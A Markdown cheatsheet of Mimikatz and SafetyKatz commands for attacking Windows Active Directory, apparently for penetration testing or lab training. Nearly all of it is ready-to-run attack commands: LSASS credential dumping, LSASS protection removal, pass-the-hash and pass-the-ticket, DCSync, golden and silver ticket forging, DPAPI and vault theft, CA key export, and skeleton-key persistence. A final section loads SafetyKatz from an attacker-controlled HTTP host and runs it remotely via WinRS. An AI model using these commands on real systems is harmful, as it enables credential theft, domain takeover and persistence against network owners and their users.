# Mimikatz & SafetyKatz Cheatsheet

---

## Mimikatz Core Commands

```text
# Elevate privileges
privilege::debug

# Dump LSASS credentials, AES/Kerberos keys, tickets
sekurlsa::logonpasswords
sekurlsa::ekeys
sekurlsa::tickets /export

# Parse offline minidump
sekurlsa::minidump C:\AD\Tools\lsass.dmp
sekurlsa::logonpasswords

# Bypass LSASS PPL (mimidrv.sys)
!drv::install C:\AD\Tools\mimidrv.sys
!processprotect /process:lsass.exe /remove

# Overpass-the-Hash / Pass-the-Hash
sekurlsa::pth /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /run:cmd.exe
sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:cmd.exe

# Pass-the-Ticket
kerberos::ptt <TICKET.kirbi>
kerberos::list
kerberos::purge

# DCSync
lsadump::dcsync /user:<DOMAIN_SHORT>\krbtgt
lsadump::dcsync /user:<DOMAIN_SHORT>\Administrator
lsadump::dcsync /all /csv

# Golden & Silver Tickets
kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES256> /ptt
kerberos::golden /user:Administrator /domain:<CHILD_DOMAIN> /sid:<CHILD_SID> /sids:<ENTERPRISE_ADMIN_SID> /aes256:<CHILD_KRBTGT_AES256> /ptt
kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<DOMAIN_SID> /target:<TARGET> /service:cifs /aes256:<SERVICE_AES256> /ptt

# LSA / SAM / DPAPI / Vaults
lsadump::lsa /patch
vault::cred /patch
dpapi::cred /in:C:\Users\<USER>\AppData\Local\Microsoft\Credentials\<GUID>

# AD CS CA Private Key Export
crypto::certificates /systemstore:local_machine /export

# DC Persistence (Skeleton Key & MemSSP)
misc::skeleton
misc::memssp
```

---

## SafetyKatz & In-Memory Loader

```cmd
:: Direct execution
SafetyKatz.exe "sekurlsa::ekeys" "exit"
SafetyKatz.exe "sekurlsa::logonpasswords" "exit"
SafetyKatz.exe "sekurlsa::tickets" "exit"
SafetyKatz.exe "lsadump::dcsync /user:<DOMAIN_SHORT>\krbtgt" "exit"
SafetyKatz.exe "lsadump::lsa /patch" "exit"
SafetyKatz.exe "sekurlsa::pth /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /run:cmd.exe" "exit"

:: Via reflective PE Loader (local or HTTP)
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "sekurlsa::ekeys" "exit"
C:\AD\Tools\Loader.exe -path http://<ATTACKER_IP>/SafetyKatz.exe -args "sekurlsa::ekeys" "exit"

:: Remote execution via WinRS
echo F | xcopy C:\AD\Tools\Loader.exe \\<TARGET>\C$\Users\Public\Loader.exe /Y
winrs -r:<TARGET> C:\Users\Public\Loader.exe -path http://<ATTACKER_IP>/SafetyKatz.exe -args "sekurlsa::ekeys" "exit"
```

